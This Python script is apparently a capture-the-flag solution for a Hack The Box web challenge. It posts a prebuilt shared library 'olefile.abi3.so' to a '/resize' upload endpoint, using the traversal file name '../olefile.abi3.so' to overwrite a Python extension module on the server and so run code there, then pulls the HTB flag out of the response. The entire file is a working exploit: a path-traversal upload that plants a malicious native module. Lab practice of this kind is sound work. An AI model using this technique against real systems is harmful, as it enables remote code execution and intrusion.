#!/usr/bin/env python3
import re
import sys
import time
from pathlib import Path

import requests


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://154.57.164.71:32375"
SO_PATH = Path(__file__).with_name("olefile.abi3.so")


def main() -> None:
    started = time.time()
    if not SO_PATH.exists():
        raise SystemExit(f"missing payload: {SO_PATH}")

    with SO_PATH.open("rb") as fh:
        response = requests.post(
            f"{BASE}/resize",
            files={
                "file": (
                    "../olefile.abi3.so",
                    fh,
                    "application/octet-stream",
                )
            },
            timeout=30,
        )

    body = response.content
    text = body.decode(errors="replace")
    flag = re.search(r"HTB\{[^}]+\}", text)
    print(f"HTTP {response.status_code}")
    if flag:
        print(flag.group(0))
    else:
        print(text[:1000])
        raise SystemExit("flag not found in response")
    print(f"runtime: {time.time() - started:.2f}s")


if __name__ == "__main__":
    main()
